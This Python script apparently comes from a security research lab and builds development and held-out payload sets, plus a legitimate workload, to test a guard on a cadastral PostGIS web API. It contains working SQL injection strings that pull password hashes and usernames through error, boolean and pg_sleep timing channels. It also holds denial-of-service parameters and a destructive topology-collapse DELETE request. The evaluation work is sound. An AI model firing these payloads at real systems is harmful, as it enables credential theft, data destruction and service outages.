"""
Payload corpus with a development / held-out split.

Reviewer 4 objected that a 100% detection rate over the authors' own payloads is not
evidence of robustness, and asked for payloads the system has never seen, plus the
rate of correct operations rejected.

This module defines two disjoint attack sets and a legitimate workload:

  development  one payload per mutation family that motivated each guard mechanism.
               These are the payloads the guard was designed against.
  heldout      payloads built from parameter pools and construction templates that do
               not appear in the development set: different SRIDs, different
               magnitudes, different exception channels and different geometry types.
               It is generated after the guard was frozen.

Honest limitation, to be stated in the manuscript: both sets were authored by the
same researchers who wrote the guard, and the held-out set is held out procedurally,
not adversarially. It reduces, but does not remove, the circularity that Reviewer 4
identified.

Write the corpus with:
    python lab/scripts/payloads.py --out-dir lab/payloads
"""
import argparse
import json
import math
import os

import geo_config

SECTOR = geo_config.SECTOR
CX, CY = geo_config.TEST_X, geo_config.TEST_Y
PARCEL_ID = geo_config.PARCEL_ID

ENVELOPE_LINE = geo_config.ENVELOPE_LINE


def box(side, cx=CX, cy=CY):
    h = side / 2.0
    return (f"POLYGON(({cx - h} {cy - h}, {cx + h} {cy - h}, "
            f"{cx + h} {cy + h}, {cx - h} {cy + h}, {cx - h} {cy - h}))")


def ring(vertices, radius, cx=CX, cy=CY):
    pts = [f"{cx + radius * math.cos(2 * math.pi * i / vertices):.3f} "
           f"{cy + radius * math.sin(2 * math.pi * i / vertices):.3f}"
           for i in range(vertices)]
    pts.append(pts[0])
    return "POLYGON((" + ", ".join(pts) + "))"


def case(cid, vector, method, path, params, family):
    return {"id": cid, "vector": vector, "method": method, "path": path,
            "params": params, "family": family}


# ---------------------------------------------------------------------------
# V1: coordinate reference system confusion in a metric proximity query
# ---------------------------------------------------------------------------
def v1(development: bool):
    if development:
        pool = [(4326, 0.5), (4326, 1.0), (32719, 0.5), (3857, 0.5), (0, 0.5)]
    else:
        pool = [(4269, 2.0), (32618, 0.25), (32717, 5.0), (900913, 1.0)]
    out = []
    for i, (srid, dist) in enumerate(pool):
        out.append(case(f"V1-{'dev' if development else 'ho'}-{i:02d}", "V1", "GET",
                        "/predios/radio",
                        {"x": geo_config.TEST_LON, "y": geo_config.TEST_LAT, "distancia": dist,
                         "srid": srid, "sector": SECTOR},
                        "angular coordinates in a metric proximity query"))
    if not development:
        out.extend([
            case("V1-ho-10", "V1", "GET", "/predios/radio",
                 {"x": geo_config.TEST_LAT, "y": geo_config.TEST_LON, "distancia": 0.5, "srid": 4326,
                  "sector": SECTOR}, "swapped latitude/longitude"),
            case("V1-ho-11", "V1", "GET", "/predios/radio",
                 {"x": CX, "y": CY, "distancia": 2000.0, "srid": geo_config.SRID,
                  "sector": SECTOR}, "in-envelope coordinates with an oversized radius"),
            case("V1-ho-12", "V1", "GET", "/predios/radio",
                 {"x": geo_config.OUTSIDE_ENVELOPE_X, "y": geo_config.OUTSIDE_ENVELOPE_Y, "distancia": 50.0,
                  "srid": geo_config.SRID, "sector": SECTOR},
                 "coordinate one metre outside the domain envelope"),
            case("V1-ho-13", "V1", "GET", "/predios/radio",
                 {"x": CX, "y": CY, "distancia": 150.0, "srid": geo_config.SRID,
                  "sector": geo_config.OUTSIDE_SECTOR},
                 "substituted sector outside the caller's scope"),
            case("V1-ho-14", "V1", "GET", "/predios/bbox",
                 {"wkt_geom": box(100.0), "sector": geo_config.OUTSIDE_SECTOR},
                 "substituted sector outside the caller's scope"),
        ])
    else:
        out.extend([
            case("V1-dev-10", "V1", "GET", "/predios/radio",
                 {"x": 389840.8, "y": 8248727.8, "distancia": 0.5, "srid": 4326,
                  "sector": SECTOR}, "coordinates from a different UTM zone"),
            case("V1-dev-11", "V1", "GET", "/predios/radio",
                 {"x": geo_config.TEST_LON, "y": geo_config.TEST_LAT, "distancia": 0.5,
                  "srid": geo_config.SRID, "sector": SECTOR},
                 "geographic values declared as metric"),
            case("V1-dev-12", "V1", "GET", "/predios/radio",
                 {"x": CX, "y": CY, "distancia": 150.0, "srid": geo_config.SRID,
                  "sector": geo_config.OUTSIDE_SECTOR},
                 "substituted sector outside the caller's scope"),
        ])
    return out


# ---------------------------------------------------------------------------
# V2: bounding-box / GiST poisoning
# ---------------------------------------------------------------------------
def v2(development: bool):
    if development:
        geoms = [
            (ENVELOPE_LINE, "zero-area antipodal linestring"),
            ("LINESTRING(270000 8650000, 300000 8690000)", "diagonal spanning the domain"),
            (box(600.0), "envelope above the area quota"),
            ("POINT(278957 8667542)", "point poison for the bounding-box operator"),
        ]
    else:
        geoms = [
            ("MULTILINESTRING((260000 8640000, 310000 8700000), (260000 8700000, 310000 8640000))",
             "multi-linestring poison"),
            (box(501.0), "envelope just above the area quota"),
            ("POLYGON((%s %s, %s %s, %s %s, %s %s, %s %s),"
             "(%s %s, %s %s, %s %s, %s %s, %s %s))" % (
                 geo_config.X_MIN, geo_config.Y_MIN, geo_config.X_MAX, geo_config.Y_MIN,
                 geo_config.X_MAX, geo_config.Y_MAX, geo_config.X_MIN, geo_config.Y_MAX,
                 geo_config.X_MIN, geo_config.Y_MIN,
                 CX - 7, CY + 8, CX + 3, CY + 8, CX + 3, CY + 18,
                 CX - 7, CY + 18, CX - 7, CY + 8),
             "valid polygon with a hole whose envelope spans the domain"),
            ("GEOMETRYCOLLECTION(POINT(278957 8667542), " + box(400.0) + ")", "collection poison"),
            ("POLYGON Z ((%s %s 10, %s %s 10, %s %s 10, %s %s 10, %s %s 10))" % (
                 CX - 57, CY - 42, CX + 43, CY - 42, CX + 43, CY + 58,
                 CX - 57, CY + 58, CX - 57, CY - 42), "three-dimensional envelope"),
        ]
    return [case(f"V2-{'dev' if development else 'ho'}-{i:02d}", "V2", "GET",
                 "/predios/bbox", {"wkt_geom": g, "sector": SECTOR}, fam)
            for i, (g, fam) in enumerate(geoms)]


# ---------------------------------------------------------------------------
# V3: exception-channel blind inference
# ---------------------------------------------------------------------------
def v3(development: bool):
    valid = box(100.0)[:-1]
    if development:
        tails = [
            ("AND 1=(CASE WHEN (SELECT SUBSTR(password_hash,1,1) FROM catastro_usuarios "
             "WHERE username='admin')='a' THEN ST_SRID(ST_GeomFromText('POLYGON((0 0, 1 1))')) "
             "ELSE 1 END) --", "conditional GEOS exception"),
            ("AND 1=1 --", "boolean tautology"),
        ]
    else:
        tails = [
            ("AND 1=(CASE WHEN (SELECT SUBSTR(username,1,1) FROM catastro_usuarios "
             "WHERE id=1)='a' THEN 1/0 ELSE 1 END) --", "division-by-zero oracle"),
            ("AND 1=(CASE WHEN (SELECT COUNT(*) FROM catastro_titulares)>0 "
             "THEN ST_Area(ST_GeomFromText('LINESTRING(0 0, 1 1)')) ELSE 1 END) --",
             "unexpected geometry type oracle"),
            ("; SELECT pg_sleep(1); --", "time-based channel"),
            ("AND (SELECT 1 FROM catastro_usuarios WHERE role='superadmin_catastro') IS NOT NULL --",
             "existence oracle"),
        ]
    out = []
    for i, (tail, fam) in enumerate(tails):
        payload = valid + f"', 32718)) {tail}"
        out.append(case(f"V3-{'dev' if development else 'ho'}-{i:02d}", "V3", "GET",
                        "/predios/poligono", {"wkt_polygon": payload}, fam))
    return out


# ---------------------------------------------------------------------------
# V4: algorithmic denial of service through candidate cardinality
# ---------------------------------------------------------------------------
def v4(development: bool):
    if development:
        combos = [(25000, 100.0, 16), (1000, 100.0, 16), (25000, 10.0, 1)]
    else:
        combos = [(5001, 50.0, 8), (50000, 100.0, 16), (999999, 1.0, 1), (51, 500.0, 64)]
    out = []
    for i, (limite, buf, q) in enumerate(combos):
        out.append(case(f"V4-{'dev' if development else 'ho'}-{i:02d}", "V4", "GET",
                        "/predios/analisis-expansion",
                        {"buffer_metros": buf, "quad_segs": q, "limite": limite},
                        "municipality-wide aggregation with a caller-supplied count"))
    return out


# ---------------------------------------------------------------------------
# V5: geometry type coercion against DE-9IM containment
# ---------------------------------------------------------------------------
def v5(development: bool):
    if development:
        geoms = [
            ("GEOMETRYCOLLECTION(POINT(278957 8667542), " + box(500.0) + ")",
             "anchored geometry collection"),
            (("POLYGON((%s %s, %s %s, %s %s, %s %s, %s %s))" % (
                CX - 57, CY - 42, CX + 43, CY + 58, CX + 43, CY - 42,
                CX - 57, CY + 58, CX - 57, CY - 42)), "self-intersecting bowtie"),
        ]
    else:
        geoms = [
            ("MULTIPOLYGON(((" + box(300.0)[9:-2] + ")))", "multipolygon coercion"),
            ("POLYGON Z ((%s %s 5, %s %s 5, %s %s 5, %s %s 5, %s %s 5))" % (
                 CX - 57, CY - 42, CX + 43, CY - 42, CX + 43, CY + 58,
                 CX - 57, CY + 58, CX - 57, CY - 42), "three-dimensional parcel"),
            ("POLYGON EMPTY", "empty geometry"),
            (box(100.0, cx=geo_config.FAR_X, cy=geo_config.FAR_Y),
             "geometry outside the municipal envelope"),
            (("LINESTRING(%s %s, %s %s)" % (CX - 57, CY - 42, CX + 43, CY + 58)),
             "linestring as parcel boundary"),
        ]
    return [case(f"V5-{'dev' if development else 'ho'}-{i:02d}", "V5", "POST",
                 "/ficha/geometria", {"id_lote": PARCEL_ID, "wkt_geom": g}, fam)
            for i, (g, fam) in enumerate(geoms)]


# ---------------------------------------------------------------------------
# V6: topological grid-snap collapse
# ---------------------------------------------------------------------------
def v6(development: bool):
    tols = [5000.0, 100.0] if development else [0.1, 1.0, 10000.0, 0.051]
    return [case(f"V6-{'dev' if development else 'ho'}-{i:02d}", "V6", "DELETE",
                 "/predios/depurar-topologia",
                 {"tolerancia": t, "area_minima": 1.0, "cod_sector": SECTOR},
                 f"grid snap tolerance {t} m")
            for i, t in enumerate(tols)]


# ---------------------------------------------------------------------------
# Legitimate cadastral workload
# ---------------------------------------------------------------------------
def legitimate():
    out = []
    idx = 0

    def add(method, path, params, fam):
        nonlocal idx
        out.append(case(f"LGT-{idx:03d}", "LEGIT", method, path, params, fam))
        idx += 1

    # Sampling points inside the dense urban core used by the testbed.
    points = [(CX + dx, CY + dy) for dx in (-600, -300, 0, 300, 600)
              for dy in (-900, -300, 300, 900)]

    for px, py in points:
        for dist in (10.0, 50.0, 150.0, 500.0):
            add("GET", "/predios/radio",
                {"x": px, "y": py, "distancia": dist, "srid": geo_config.SRID,
                 "sector": SECTOR},
                f"proximity query at {dist} m")

    for px, py in points[:10]:
        for side in (40.0, 120.0, 300.0, 495.0):
            add("GET", "/predios/bbox", {"wkt_geom": box(side, px, py), "sector": SECTOR},
                f"viewport of {side} m side")

    for px, py in points[:6]:
        for vertices in (4, 8, 32, 120):
            add("GET", "/predios/poligono",
                {"wkt_polygon": ring(vertices, 60.0, px, py)},
                f"map polygon with {vertices} vertices")

    for px, py in points[:12]:
        add("POST", "/ficha/geometria",
            {"id_lote": PARCEL_ID, "wkt_geom": ring(8, 40.0, px, py)},
            "parcel update")

    # A parcel with an inner courtyard: a valid polygon with an interior ring.
    add("POST", "/ficha/geometria",
        {"id_lote": PARCEL_ID,
         "wkt_geom": ("POLYGON((%s %s, %s %s, %s %s, %s %s, %s %s),"
                      "(%s %s, %s %s, %s %s, %s %s, %s %s))" % (
                          CX - 57, CY - 42, CX + 43, CY - 42, CX + 43, CY + 58,
                          CX - 57, CY + 58, CX - 57, CY - 42,
                          CX - 17, CY - 2, CX + 3, CY - 2, CX + 3, CY + 18,
                          CX - 17, CY + 18, CX - 17, CY - 2))},
        "parcel with an interior courtyard ring")

    for tol in (0.001, 0.005, 0.01, 0.02, 0.05):
        add("DELETE", "/predios/depurar-topologia",
            {"tolerancia": tol, "area_minima": 1.0, "cod_sector": SECTOR},
            f"topology maintenance at {tol} m")

    for buf in (10.0, 25.0, 50.0, 100.0):
        for q in (1, 8, 16):
            add("GET", "/predios/analisis-expansion",
                {"buffer_metros": buf, "quad_segs": q, "limite": 50, "cod_sector": SECTOR},
                f"sector analysis with {buf} m buffer and q={q}")

    for lim in (1, 10, 25, 50):
        add("GET", "/predios/analisis-expansion",
            {"buffer_metros": 50.0, "quad_segs": 8, "limite": lim},
            f"municipality-wide analysis capped at {lim} candidates")

    return out


def build():
    development = v1(True) + v2(True) + v3(True) + v4(True) + v5(True) + v6(True)
    heldout = v1(False) + v2(False) + v3(False) + v4(False) + v5(False) + v6(False)
    return development, heldout, legitimate()


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--out-dir", default=os.path.join("lab", "payloads"))
    args = parser.parse_args()

    development, heldout, legit = build()
    os.makedirs(args.out_dir, exist_ok=True)

    for name, rows in (("development", development), ("heldout", heldout),
                       ("legitimate", legit)):
        path = os.path.join(args.out_dir, f"{name}.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump({"count": len(rows), "cases": rows}, f, indent=2, ensure_ascii=False)
        print(f"{name}: {len(rows)} cases -> {path}")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
